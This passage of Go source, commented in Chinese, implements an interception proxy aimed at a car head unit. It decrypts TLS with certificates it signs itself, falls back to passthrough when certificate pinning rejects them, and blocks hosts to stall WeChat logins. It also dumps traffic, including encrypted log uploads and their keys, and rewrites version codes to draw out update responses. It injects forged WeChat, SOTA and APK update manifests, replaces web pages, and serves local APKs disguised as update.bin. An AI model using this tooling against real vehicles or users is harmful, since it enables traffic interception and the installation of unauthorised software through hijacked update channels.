			fmt.Fprint(conn, "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
			return
		}
	}
	f, err := os.Open(target)
	if err != nil {
		fmt.Fprint(conn, "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
		return
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return
	}
	size := st.Size()
	start, end := int64(0), size-1
	partial := false
	if rg := req.Header.Get("Range"); strings.HasPrefix(rg, "bytes=") {
		var a, b int64 = -1, -1
		spec := strings.TrimPrefix(rg, "bytes=")
		if i := strings.Index(spec, "-"); i >= 0 {
			if v, e := strconv.ParseInt(strings.TrimSpace(spec[:i]), 10, 64); e == nil {
				a = v
			}
			if rest := strings.TrimSpace(spec[i+1:]); rest != "" {
				if v, e := strconv.ParseInt(rest, 10, 64); e == nil {
					b = v
				}
			}
		}
		if a >= 0 {
			start = a
		}
		if b >= 0 && b < size {
			end = b
		}
		partial = true
	}
	if start < 0 || start >= size {
		start = 0
	}
	if end < start {
		end = size - 1
	}
	length := end - start + 1
	code := "200 OK"
	if partial {
		code = "206 Partial Content"
	}
	fmt.Fprintf(conn, "HTTP/1.1 %s\r\n", code)
	ctype := contentTypeOf(target)
	disp := ""
	if strings.EqualFold(filepath.Ext(target), ".apk") {
		disp = fmt.Sprintf("attachment; filename=\"%s\"", filepath.Base(target))
	}
	// 下载通道实验：?ct=octet 改 MIME，?cd=0 去掉 attachment，?name=xxx 改文件名
	q := req.URL.Query()
	if v := q.Get("ct"); v == "octet" {
		ctype = "application/octet-stream"
	} else if v == "bin" {
		ctype = "application/octet-stream"
		disp = "attachment; filename=\"" + "update.bin" + "\""
	} else if v == "zip" {
		ctype = "application/zip"
		disp = "attachment; filename=\"update.zip\""
	}
	if q.Get("cd") == "0" {
		disp = ""
	}
	fmt.Fprintf(conn, "Content-Type: %s\r\n", ctype)
	if disp != "" {
		fmt.Fprintf(conn, "Content-Disposition: %s\r\n", disp)
	}
	fmt.Fprintf(conn, "Cache-Control: no-store\r\n")
	fmt.Fprintf(conn, "Accept-Ranges: bytes\r\n")
	fmt.Fprintf(conn, "Content-Length: %d\r\n", length)
	if partial {
		fmt.Fprintf(conn, "Content-Range: bytes %d-%d/%d\r\n", start, end, size)
	}
	fmt.Fprintf(conn, "Connection: close\r\n\r\n")
	if req.Method == "HEAD" {
		logf("HEAD %s  %d 字节 → %s", filepath.Base(target), size, conn.RemoteAddr())
		return
	}
	if _, err := f.Seek(start, io.SeekStart); err != nil {
		return
	}
	n, _ := io.CopyN(conn, f, length)
	logf("下发文件 %s  %d 字节 (range %d-%d/%d) ← %s",
		filepath.Base(target), n, start, end, size, conn.RemoteAddr())
}

func handleConn(conn net.Conn, auth *authority, scheme string) {
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(60 * time.Second))
	br := bufio.NewReader(conn)
	for {
		req, err := http.ReadRequest(br)
		if err != nil {
			return
		}
		host := req.Host
		if h, _, e := net.SplitHostPort(host); e == nil {
			host = h
		}
		// 域名阻断：命中则立刻 502，用于把微信卡在登录流程
		if len(cfg.blockHosts) > 0 {
			lh := strings.ToLower(host)
			for _, b := range cfg.blockHosts {
				if lh == b || strings.HasSuffix(lh, "."+b) {
					logf("BLOCK %s%s  ← %s", host, req.URL.Path, req.RemoteAddr)
					fmt.Fprintf(conn, "HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
					return
				}
			}
		}
		// 全量捕获：对指定域名打印 method / 完整 URL / 全部头 / 请求体
		if len(cfg.dumpHosts) > 0 {
			lh := strings.ToLower(host)
			for _, d := range cfg.dumpHosts {
				if d == "*" || lh == d || strings.HasSuffix(lh, "."+d) {
					logf("════ DUMP %s %s%s", req.Method, host, req.URL.RequestURI())
					for k, vs := range req.Header {
						logf("      H  %s: %s", k, trunc(strings.Join(vs, " | "), 4000))
					}
					if req.ContentLength > 0 {
						rb, _ := io.ReadAll(io.LimitReader(req.Body, 32<<20))
						// 关键：读完必须放回，否则转发时 body 为空
						req.Body = io.NopCloser(bytes.NewReader(rb))
						if printable(rb) {
							pb := maybeGunzip(rb)
							logf("      B  %s", trunc(string(pb), 4000))
							sniff("请求", pb)
						} else {
							logf("      B(hex) %x", rb[:min(len(rb), 256)])
						}
					}
					break
				}
			}
		}
		// 诱导实验：把版本号改小，让服务端返回"有包"的完整结构（学习响应 schema）
		if strings.Contains(strings.ToLower(req.URL.Path), "sota/1.0/check") &&
			req.Body != nil && req.ContentLength > 0 {
			rb, _ := io.ReadAll(io.LimitReader(req.Body, 1<<20))
			saveSotaReq(rb)
			if strings.Contains(strings.ToLower(req.URL.Path), "cloudres") {
				saveCloudReq(rb)
			}
			nb := rb
			for _, pkg := range []string{`com\.ftms\.car23mm`, `com\.huawei\.hmsforcar\.onlinemanual`} {
				pat := regexp.MustCompile(`("package_name":"` + pkg + `","version_code":)\d+`)
				if pat.Match(nb) {
					nb = pat.ReplaceAll(nb, []byte(`${1}1`))
					logf("     ★ 已把 %s 的 version_code 改为 1（诱导真实有包响应）", pkg)
				}
			}
			req.Body = io.NopCloser(bytes.NewReader(nb))
			if len(nb) != len(rb) {
				req.ContentLength = int64(len(nb))
				req.Header.Del("Content-Length")
				req.Header.Set("Content-Length", fmt.Sprintf("%d", len(nb)))
			}
		}
		fullURI := req.URL.RequestURI() // 含 query，云控接口的参数在这里
		hit := isStorePath(req.URL.Path)
		tag := "   "
		if hit {
			tag = "★★★"
		}
		logf("%s %s %s%s", tag, strings.ToUpper(scheme), host, fullURI)
		if ua := req.Header.Get("User-Agent"); ua != "" {
			logf("      UA %s", trunc(ua, 100))
		}

		// 大文件回传：/__upload/<文件名>，正文原样落盘到 /data/local/tmp/upload/<文件名>，本地即答、不转发上游
		if strings.HasPrefix(req.URL.Path, "/__upload/") {
			name := req.URL.Path[len("/__upload/"):]
			if i := strings.LastIndexByte(name, '/'); i >= 0 {
				name = name[i+1:]
			}
			if name == "" || strings.ContainsAny(name, `\/:*?"<>|`) {
				name = "unnamed.bin"
			}
			raw, err := io.ReadAll(io.LimitReader(req.Body, 64<<20))
			if err == nil {
				_ = os.MkdirAll("/data/local/tmp/upload", 0o755)
				if err2 := os.WriteFile("/data/local/tmp/upload/"+name, raw, 0o644); err2 == nil {
					logf("UPLOAD %s %d B", name, len(raw))
				} else {
					logf("UPLOAD %s 写失败: %v", name, err2)
				}
			} else {
				logf("UPLOAD %s 读正文失败: %v", name, err)
			}
			fmt.Fprint(conn, "HTTP/1.1 204 No Content\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
			return
		}
		// 页面探针回传：/__beacon?d=<urlencoded>，只写日志，便于远程读结果
		if strings.HasPrefix(req.URL.Path, "/__beacon") {
			logf("PAGEBEACON %s", trunc(req.URL.RawQuery, 3000))
			fmt.Fprint(conn, "HTTP/1.1 204 No Content\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
			return
		}
		// 本地页面：/__www/<文件名> 从 -www 目录下发（车机 WebView 探针用）
		if strings.HasPrefix(req.URL.Path, "/__www/") {
			serveAPK(conn, req)
			return
		}
		// 本地 APK 下发（.json 不再拦截：车机大量 JSON 接口需要原样透传+抓正文）
		lp := strings.ToLower(req.URL.Path)
		if strings.HasPrefix(req.URL.Path, "/__apk/") ||
			strings.HasPrefix(req.URL.Path, "/__file/") ||
			strings.HasSuffix(lp, ".apk") || strings.HasSuffix(lp, ".bin") ||
			strings.HasSuffix(lp, ".zip") {
			serveAPK(conn, req)
			return
		}
		// 页面替换（车机只能点链接访问的域名 → 返回我们自己的页面）
		if code, ctype, body, ok := maybeServePage(host, req.URL.Path, req.Method); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}
		// 微信更新清单注入
		if code, ctype, body, ok := maybeInjectWechat(host, req.URL.Path); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}
		// SOTA 注入
		if code, ctype, body, ok := maybeInjectStore(host, req.URL.Path); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}
		if code, ctype, body, ok := maybeInjectApkUpgrade(host, req.URL.Path); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}
		if code, ctype, body, ok := maybeInjectSota(host, req.URL.Path); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}
		// 云控注入
		if code, ctype, body, ok := maybeInjectCloudres(host, req.URL.Path); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}
		// 注入
		if code, ctype, body, ok := maybeInject(host, req.URL.Path); ok {
			fmt.Fprintf(conn, "HTTP/1.1 %d OK\r\nContent-Type: %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n",
				code, ctype, len(body))
			conn.Write(body)
			return
		}

		// 微信 rmonitor 日志上传（Content-Encoding: encrypt）与
		// 微信「上传日志」的 stackreport（明文 octet-stream，50KB 一片）：
		// 正文必须完整落盘并以完整字节转发（截断 → 服务端解不开/400）
		if shouldCaptureUpload(host, req) {
			raw, err := io.ReadAll(io.LimitReader(req.Body, 64<<20))
			if err == nil && len(raw) > 0 {
				if f := saveRawBody(host+req.URL.RequestURI(), "", raw); f != "" {
					logf("      ★ 上传正文 %d B → %s   key=%s", len(raw), f, req.Header.Get("X-Encryption-Key"))
				}
				req.Body = io.NopCloser(bytes.NewReader(raw))
				req.ContentLength = int64(len(raw))
				req.TransferEncoding = nil
				req.Header.Del("Content-Length")
				req.Header.Set("Content-Length", strconv.Itoa(len(raw)))
			}
		}

		// 转发
		outReq := req.Clone(context.Background())
		outReq.RequestURI = ""
		outReq.URL.Scheme = scheme
		outReq.URL.Host = req.Host
		outReq.Host = req.Host
		if scheme == "http" && req.URL.Port() == "" {
			outReq.URL.Host = host
		}
		outReq.Header.Del("Connection")
		outReq.Header.Del("Proxy-Connection")
		outReq.Header.Del("Accept-Encoding") // 强制服务端返回未压缩响应
		// 只删「车机误标成 gzip/deflate 但实际是明文」的标记；
		// encrypt 是微信 rmonitor 的 AES 加密标记，删了服务端就解不开（会回 400）
		if ce := strings.ToLower(strings.TrimSpace(outReq.Header.Get("Content-Encoding"))); ce != "" &&
			!strings.Contains(ce, "encrypt") &&
			(strings.Contains(ce, "gzip") || strings.Contains(ce, "deflate")) {
			outReq.Header.Del("Content-Encoding")
		}

		resp, err := transport.RoundTrip(outReq)
		if err != nil {
			logf("      ✗ 转发失败 %s%s : %v", host, req.URL.Path, err)
			fmt.Fprintf(conn, "HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
			return
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 16<<20))
		resp.Body.Close()
		// 响应体一律先解压再判定（腾讯服务几乎全部 gzip，不解压等于永远抓不到内容）
		dec := decodeResp(body, resp.Header.Get("Content-Encoding"))
		inDump := false
		lh2 := strings.ToLower(host)
		for _, d := range cfg.dumpHosts {
			if d == "*" || lh2 == d || strings.HasSuffix(lh2, "."+d) {
				inDump = true
				break
			}
		}
		if hit {
			logf("      ← %d %s  %d B (解码后 %d B)  ★", resp.StatusCode,
				http.StatusText(resp.StatusCode), len(body), len(dec))
		} else {
			logf("      ← %d  %d B (解码后 %d B)", resp.StatusCode, len(body), len(dec))
		}
		logRespBody(host, req.URL.Path, dec, inDump)
		fmt.Fprintf(conn, "HTTP/1.1 %d %s\r\n", resp.StatusCode, http.StatusText(resp.StatusCode))
		for k, vs := range resp.Header {
			lk := strings.ToLower(k)
			if lk == "connection" || lk == "transfer-encoding" || lk == "content-length" {
				continue
			}
			for _, v := range vs {
				fmt.Fprintf(conn, "%s: %s\r\n", k, v)
			}
		}
		fmt.Fprintf(conn, "Content-Length: %d\r\nConnection: close\r\n\r\n", len(body))
		conn.Write(body)
		return
	}
}

func trunc(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

// decodeResp 解压响应体，只用于日志；转发给车机的仍是原始字节
func decodeResp(body []byte, enc string) []byte {
	le := strings.ToLower(enc)
	switch {
	case strings.Contains(le, "gzip"):
		if zr, err := gzip.NewReader(bytes.NewReader(body)); err == nil {
			defer zr.Close()
			if d, err := io.ReadAll(io.LimitReader(zr, 8<<20)); err == nil {
				return d
			}
		}
	case strings.Contains(le, "deflate"):
		if zr, err := zlib.NewReader(bytes.NewReader(body)); err == nil {
			defer zr.Close()
			if d, err := io.ReadAll(io.LimitReader(zr, 8<<20)); err == nil {
				return d
			}
		}
	}
	return body
}

// dumpBody 把完整响应体落盘。日志只留摘要，避免大包把 log 撑爆。
// 路径：/data/local/tmp/dump/<纳秒>-<host>_<path>.bin
func dumpBody(host, path string, body []byte) string {
	dir := "/data/local/tmp/dump"
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return ""
	}
	safe := strings.NewReplacer("/", "_", "?", "_", "&", "_", "=", "_", ":", "_").Replace(host + path)
	if len(safe) > 90 {
		safe = safe[:90]
	}
	name := fmt.Sprintf("%s/%d-%s.bin", dir, time.Now().UnixNano(), safe)
	if err := os.WriteFile(name, body, 0o644); err != nil {
		return ""
	}
	return name
}

// saveMQTTPayload 把一条 MQTT PUBLISH 的正文落盘，便于离线解码（shadow/loc 等）。
// 路径：/data/local/tmp/dump/mqtt/<纳秒>-<方向>-<topic>.bin
func saveMQTTPayload(dir, topic string, payload []byte) string {
	d := "/data/local/tmp/dump/mqtt"
	if err := os.MkdirAll(d, 0o755); err != nil {
		return ""
	}
	safe := strings.NewReplacer("/", "_", "+", "p", "#", "h", ":", "_", " ", "_").Replace(topic)
	if len(safe) > 80 {
		safe = safe[:80]
	}
	name := fmt.Sprintf("%s/%d-%s-%s.bin", d, time.Now().UnixNano(), dir, safe)
	if err := os.WriteFile(name, payload, 0o644); err != nil {
		return ""
	}
	return name
}

// pageHosts 是「我们要替换其响应」的域名后缀（车机只能顺着链接点进这些页面）
// 由 -pagehosts 覆盖，逗号分隔
var pageHosts = []string{"grozal.com"}

var pageHostsArg = flag.String("pagehosts", "grozal.com", "要替换成我们页面的域名后缀，逗号分隔（如 grozal.com,yunxin.163.com）")

func isForceMITM(host string) bool {
	h := strings.ToLower(strings.TrimSpace(host))
	if h == "" {
		return false
	}
	for _, d := range pageHosts {
		if h == d || strings.HasSuffix(h, "."+d) {
			return true
		}
	}
	return false
}

// maybeServePage 把命中 pageHosts 的请求替换成本地页面。
// 规则：路径最后一段在 -www 目录里存在就下发该文件，否则下发 index.html。
// 这样车机点任何 agreement/隐私政策 链接，看到的都是我们自己的页面。
func maybeServePage(host, path, method string) (int, string, []byte, bool) {
	if !isForceMITM(host) || cfg.wwwDir == "" {
		return 0, "", nil, false
	}
	// 只拦页面类 GET/HEAD；POST/接口调用原样转发，避免把 SDK 打挂
	if method != "" && method != "GET" && method != "HEAD" {
		return 0, "", nil, false
	}
	lp := strings.ToLower(path)
	// 四维地图等主力应用：只在 /__ 前缀下替换，避免影响正常业务页面
	lh := strings.ToLower(host)
	for _, safe := range []string{"mapbar.com", "mapbar.cn"} {
		if lh == safe || strings.HasSuffix(lh, "."+safe) {
			if !strings.HasPrefix(lp, "/__") {
				return 0, "", nil, false
			}
		}
	}
	// 七鱼客服：只替换入口页 /client/sdk 与委托页 delegate.html，
	// 其余（尤其 /webapi/*.action 轮询接口）原样转发，否则 SDK 拿到 HTML 会整页报「服务器异常」
	for _, narrow := range []string{"qiyukf.com", "qiyukf.net"} {
		if lh == narrow || strings.HasSuffix(lh, "."+narrow) {
			if !strings.Contains(lp, "delegate.html") && !strings.Contains(lp, "/client/sdk") {
				return 0, "", nil, false
			}
		}
	}
	// 车厂 H5（导航 App 的隐私/分享/帮助页、座舱 H5 框架 yfmp）：
	// 只替换这几个明确入口，遥测（ingest2 等）与其它接口原样放行
	for _, oem := range []string{"autoai.com"} {
		if lh == oem || strings.HasSuffix(lh, "."+oem) {
			allow := strings.Contains(lp, "collectlist") || strings.Contains(lp, "sharelist") ||
				strings.Contains(lp, "usinghelp") || strings.Contains(lp, "registration.html") ||
				strings.Contains(lp, "/yfmp/") || strings.Contains(lp, "appstore") ||
				strings.Contains(lp, "23mm-plus-h5")
			if !allow {
				return 0, "", nil, false
			}
		}
	}
	// 不劫持明显是接口/资源的请求，避免把 SDK 打挂
	for _, suf := range []string{".js", ".css", ".png", ".jpg", ".jpeg", ".gif", ".woff", ".ttf", ".ico", ".svg"} {
		if strings.HasSuffix(lp, suf) {
			return 0, "", nil, false
		}
	}
	name := filepath.Base(path)
	if name == "/" || name == "." || name == "" {
		name = "index.html"
	}
	cand := filepath.Join(cfg.wwwDir, name)
	b, err := os.ReadFile(cand)
	if err != nil {
		b, err = os.ReadFile(filepath.Join(cfg.wwwDir, "index.html"))
		if err != nil {
			return 0, "", nil, false
		}
		name = "index.html"
	}
	logf("★★★ 页面替换 %s%s → %s (%d 字节)", host, path, name, len(b))
	return 200, contentTypeOf(cand), b, true
}

// shouldCaptureUpload 判断是否是需要完整落盘的「日志上传」类请求：
//   - 微信 rmonitor / bugly：upload-file、upload-json（AES，头部带 X-Encryption-Key）
//   - 微信「上传日志」：szsupport.weixin.qq.com/cgi-bin/mmsupport-bin/stackreport（明文分片）
func shouldCaptureUpload(host string, req *http.Request) bool {
	if req.Body == nil {
		return false
	}
	lh := strings.ToLower(host)
	lp := strings.ToLower(req.URL.Path)
	if strings.Contains(strings.ToLower(req.Header.Get("Content-Encoding")), "encrypt") ||
		req.Header.Get("X-Encryption-Key") != "" {
		return true
	}
	if strings.Contains(lp, "stackreport") || strings.Contains(lh, "szsupport.weixin.qq.com") {
		return true
	}
	if strings.Contains(lp, "upload-file") || strings.Contains(lp, "upload-json") {
		return true
	}
	// 腾讯车联 SDK 的结构化日志（明文 protobuf，含 TencentCar 的 install 日志）
	if strings.Contains(lh, "cls.tencentcs.com") && strings.Contains(lp, "structuredlog") {
		return true
	}
	return false
}

// saveRawBody 把请求正文原样落盘：/data/local/tmp/dump/req/<纳秒>-<host>_<path>.bin
func saveRawBody(host, path string, body []byte) string {
	dir := "/data/local/tmp/dump/req"
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return ""
	}
	safe := strings.NewReplacer("/", "_", "?", "_", "&", "_", "=", "_", ":", "_").Replace(host + path)
	if len(safe) > 90 {
		safe = safe[:90]
	}
	name := fmt.Sprintf("%s/%d-%s.bin", dir, time.Now().UnixNano(), safe)
	if err := os.WriteFile(name, body, 0o644); err != nil {
		return ""
	}
	return name
}

// contentTypeOf 按扩展名给本地文件定 Content-Type（页面必须给 text/html，否则 WebView 会当下载）
func contentTypeOf(path string) string {
	switch strings.ToLower(filepath.Ext(path)) {
	case ".html", ".htm":
		return "text/html; charset=utf-8"
	case ".js":
		return "application/javascript; charset=utf-8"
	case ".css":
		return "text/css; charset=utf-8"
	case ".json", ".xml", ".txt":
		return "text/plain; charset=utf-8"
	case ".png":
		return "image/png"
	case ".jpg", ".jpeg":
		return "image/jpeg"
	case ".svg":
		return "image/svg+xml"
	case ".apk":
		return "application/vnd.android.package-archive"
	}
	return "application/octet-stream"
}

// logRespBody 决定一条响应体怎么记：
//   - 命中 -dump 域名：全量（≤8KB 直接进日志，更大的落盘 + 日志留 2KB 预览）
//   - 未命中：只要 ≤2KB 且是可读文本就记（能覆盖 174B 这类小响应）
func logRespBody(host, path string, dec []byte, inDump bool) {
	if len(dec) == 0 {
		return
	}
	if inDump {
		if printable(dec) {
			if len(dec) <= 8192 {
				logf("      BODY %s", string(dec))
				sniff("响应", dec)
				sniff("响应", dec)
			} else {
				if f := dumpBody(host, path, dec); f != "" {
					logf("      BODY(大) %d B → %s", len(dec), f)
				}
				logf("      BODY… %s", trunc(string(dec), 2000))
			}
		} else {
			if f := dumpBody(host, path, dec); f != "" {
				logf("      BODY(bin) %d B → %s", len(dec), f)
			}
		}
		return
	}
	if len(dec) <= 2048 && printable(dec) {
		logf("      BODY %s", string(dec))
	}
}

// ---------------------------------------------------------------------------
// 监听
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// 自适应透传：车机侧若拒绝我们现签的证书（证书固定 / 只认特定 CA），同一条链路
// 再怎么重试也解不开，只会让该 App 断网。把这类目标记下来，后续连接不再终止 TLS，
// 而是原样转发到真实服务器；bypassTTL 后再试一次解密，万一车机信任策略变化能自动恢复。
// ---------------------------------------------------------------------------

const (
	bypassTTL    = 10 * time.Minute
	bypassMaxTTL = 24 * time.Hour
)

var (
	bypassMu     sync.Mutex
	bypassUntil  = map[string]time.Time{} // key = SNI（无 SNI 时为目的 IP）
	bypassHits   = map[string]int{}
	bypassForced []string // -passthrough：一开始就不解密的域名后缀
)

func bypassKey(sni, dstIP string) string {
	if sni != "" {
		return strings.ToLower(sni)
	}
	return dstIP
}

// isForcedBypass：命中 -passthrough 名单（后缀匹配）的目标永远不解密。
// 用途：已知的证书固定站点、以及操作者自己电脑经热点上网所依赖的域名
// （否则每次重新探测都会掐断一次自己的会话）。
func isForcedBypass(key string) bool {
	for _, sfx := range bypassForced {
		if sfx != "" && (key == sfx || strings.HasSuffix(key, "."+sfx)) {
			return true
		}
	}
	return false
}

func isBypassed(key string) bool {
	if key == "" {
		return false
	}
	if isForcedBypass(key) {
		return true
	}
	bypassMu.Lock()
	defer bypassMu.Unlock()
	t, ok := bypassUntil[key]
	return ok && time.Now().Before(t)
}

// markBypassed 记一次「客户端拒绝现签证书」。每次再次被拒，透传时长翻倍
// （10 分钟 → 20 → 40 … 最长 24 小时）：证书固定的 App 不会因为时间推移而
// 开始信任我们，固定间隔重试只会周期性地把它掐断一次。
func markBypassed(key string) {
	if key == "" {
		return
	}
	bypassMu.Lock()
	defer bypassMu.Unlock()
	// 只有「透传期到期后的再探测」才算一次新的失败；首次发现时常有多条并发连接
	// 同时被拒，它们属于同一轮，不能把退避轮次叠加上去
	hits := bypassHits[key]
	if t, ok := bypassUntil[key]; !ok || !time.Now().Before(t) {
		hits++
	}
	bypassHits[key] = hits
	ttl := bypassTTL
	for i := 1; i < hits && ttl < bypassMaxTTL; i++ {
		ttl *= 2
	}
	if ttl > bypassMaxTTL {
		ttl = bypassMaxTTL
	}
	bypassUntil[key] = time.Now().Add(ttl)
	if hits == 1 {
		logf("⇄ 透传 TLS  %s  （客户端拒绝现签证书，改为不解密原样转发）", key)
	} else {
		logf("⇄ 透传 TLS  %s  第 %d 次重试仍被拒，退避至 %s", key, hits, bypassUntil[key].Format("15:04:05"))
	}
}

// isCertRejection 只对「客户端明确拒绝」记透传；超时/EOF 之类是网络问题，不记
func isCertRejection(err error) bool {
	if err == nil {
		return false
	}
	s := err.Error()
	for _, k := range []string{"certificate", "cipher", "handshake", "alert", "EOF", "reset by peer"} {
		if strings.Contains(s, k) {
			return true
		}
	}
	return false
}

// peekClientHello 不消费数据地取出 ClientHello 里的 SNI；返回 sni（取不到为空）与是否 TLS
func peekClientHello(br *bufio.Reader) (string, bool) {
	hdr, err := br.Peek(5)
	if err != nil || len(hdr) < 5 || hdr[0] != 0x16 {
		return "", false
	}
	n := int(binary.BigEndian.Uint16(hdr[3:5]))
	rec, err := br.Peek(5 + n)
	if err != nil {
		return "", true
	}
	body := rec[5:]
	if len(body) < 4 || body[0] != 0x01 {
		return "", true
	}
	p := 4 // handshake header
	if len(body) < p+34 {
		return "", true
	}
	p += 2 + 32 // version + random
	if p+1 > len(body) {
		return "", true
	}
	sid := int(body[p])
	p += 1 + sid
	if p+2 > len(body) {
		return "", true
	}
	cs := int(binary.BigEndian.Uint16(body[p : p+2]))
	p += 2 + cs
	if p+1 > len(body) {
		return "", true
	}
	cm := int(body[p])
	p += 1 + cm
	if p+2 > len(body) {
		return "", true
	}
	extTotal := int(binary.BigEndian.Uint16(body[p : p+2]))
	p += 2
	end := p + extTotal
	if end > len(body) {
		end = len(body)
	}
	for p+4 <= end {
		et := binary.BigEndian.Uint16(body[p : p+2])
		el := int(binary.BigEndian.Uint16(body[p+2 : p+4]))
		p += 4
		if p+el > end {
			break
		}
		if et == 0x0000 && el >= 5 { // server_name
			q := p + 2        // list length
			if body[q] == 0 { // host_name
				nl := int(binary.BigEndian.Uint16(body[q+1 : q+3]))
				if q+3+nl <= p+el {
					return strings.ToLower(string(body[q+3 : q+3+nl])), true
				}
			}
		}
		p += el
	}
	return "", true
}

// passthrough 把已 peek 的连接原样接到真实目的地
func passthrough(c net.Conn, br *bufio.Reader, dstIP string, dstPort int) {
	if dstIP == "" || dstPort == 0 {
		c.Close()
		return
	}
	c.SetDeadline(time.Time{})
	up, err := net.DialTimeout("tcp", net.JoinHostPort(dstIP, strconv.Itoa(dstPort)), 10*time.Second)
	if err != nil {
		logf("透传失败 %s:%d : %v", dstIP, dstPort, err)
		c.Close()
		return
	}
	go func() { io.Copy(up, br); up.Close() }()
	io.Copy(c, up)
	c.Close()
}

// serveTLS 一条 443 类连接的统一处理：先 peek SNI → 已被拒的透传，否则解密；
// 握手被客户端拒绝则记录，让后续连接走透传。返回是否已处理（透传/解密完成）。
func serveTLS(c net.Conn, br *bufio.Reader, dstIP string, dstPort int, auth *authority, tag string) {
	c.SetReadDeadline(time.Now().Add(8 * time.Second))
	sni, isTLS := peekClientHello(br)
	c.SetReadDeadline(time.Time{})
	key := bypassKey(sni, dstIP)
	if !isTLS {
		logf("%s 非 TLS 连接 %s → 透传 %s:%d", tag, c.RemoteAddr(), dstIP, dstPort)
		passthrough(c, br, dstIP, dstPort)
		return
	}
	if isBypassed(key) && !isForceMITM(key) {
		passthrough(c, br, dstIP, dstPort)
		return
	}
	tlsCfg := &tls.Config{
		MinVersion: tls.VersionTLS12,
		GetCertificate: func(hi *tls.ClientHelloInfo) (*tls.Certificate, error) {
			return auth.leafFor(hi.ServerName)
		},
	}
	tc := tls.Server(&peekConn{Conn: c, r: br}, tlsCfg)
	if err := tc.Handshake(); err != nil {
		logf("握手失败 %s [%s] : %v", c.RemoteAddr(), key, err)
		if isCertRejection(err) {
			markBypassed(key)
		}
		c.Close()
		return
	}
	tbr := bufio.NewReader(tc)
	if hb, _ := tbr.Peek(1); len(hb) == 1 && hb[0]&0xf0 == 0x10 && dstPort != 0 && dstPort != 443 {
		handleMQTT(tc, tbr, dstIP, dstPort)
		return
	}
	handleConn(&peekConn{Conn: tc, r: tbr}, auth, "https")
}

func startHTTPS(auth *authority, certName string) error {
	ln, err := net.Listen("tcp", fmt.Sprintf(":%d", cfg.httpsPort))
	if err != nil {
		return err
	}
	logf("TLS 监听 :%d  (SNI 现签, CA=%s；被车机拒绝的目标自动透传)", cfg.httpsPort, certName)
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go func(c net.Conn) {
			defer func() { recover() }()
			dstIP, dstPort := originalDst(c)
			serveTLS(c, bufio.NewReader(c), dstIP, dstPort, auth, "443")
		}(c)
	}
}

func startHTTP(auth *authority) error {
	ln, err := net.Listen("tcp", fmt.Sprintf(":%d", cfg.httpPort))
	if err != nil {
		return err
	}
	logf("HTTP 监听 :%d", cfg.httpPort)
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go func(c net.Conn) {
			defer func() { recover() }()
			handleConn(c, auth, "http")
		}(c)
	}
}

// peekConn 允许先 peek 首字节，再把同一连接交给后续逻辑读取
type peekConn struct {
	net.Conn
	r *bufio.Reader
}

func (p *peekConn) Read(b []byte) (int, error) { return p.r.Read(b) }

// originalDst 取 REDIRECT 之前的原始目的地址（SO_ORIGINAL_DST = SOL_IP,80）

// startCatchAll 处理被 -catch 导进来的连接：
//
//	原始端口 80     → 明文 HTTP，走原有解析/注入
//	首字节 0x16     → 标准 TLS，按 SNI 现签后解密
//	其它            → 记录首字节后原样透传（MMTLS / MQTT 等无法解密，但不再有盲区）
func startCatchAll(auth *authority) error {
	ln, err := net.Listen("tcp", fmt.Sprintf(":%d", cfg.catchPort))
	if err != nil {
		return err
	}
	logf("兜底监听 :%d  (all=%v 额外端口=%v)", cfg.catchPort, cfg.catchAll, cfg.catchPorts)
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go func(c net.Conn) {
			defer func() { recover() }()
			dstIP, dstPort := originalDst(c)
			br := bufio.NewReader(c)
			pc := &peekConn{Conn: c, r: br}
			head, _ := br.Peek(1)
			first := byte(0)
			if len(head) == 1 {
				first = head[0]
			}
			switch {
			case dstPort == 80:
				handleConn(pc, auth, "http")
			case first == 0x16:
				serveTLS(c, br, dstIP, dstPort, auth, fmt.Sprintf("兜底%d", dstPort))
			default:
				if dstIP == "" {
					logf("兜底端口 %d 无法取原始目的地址，丢弃", dstPort)
					c.Close()
					return
				}
				if first&0xf0 == 0x10 {
					handleMQTT(c, br, dstIP, dstPort)
					return
				}
				logf("PASS %s:%d 首字节 %02x（非 TLS，透传）", dstIP, dstPort, first)
				up, err := net.Dial("tcp", net.JoinHostPort(dstIP, strconv.Itoa(dstPort)))
				if err != nil {
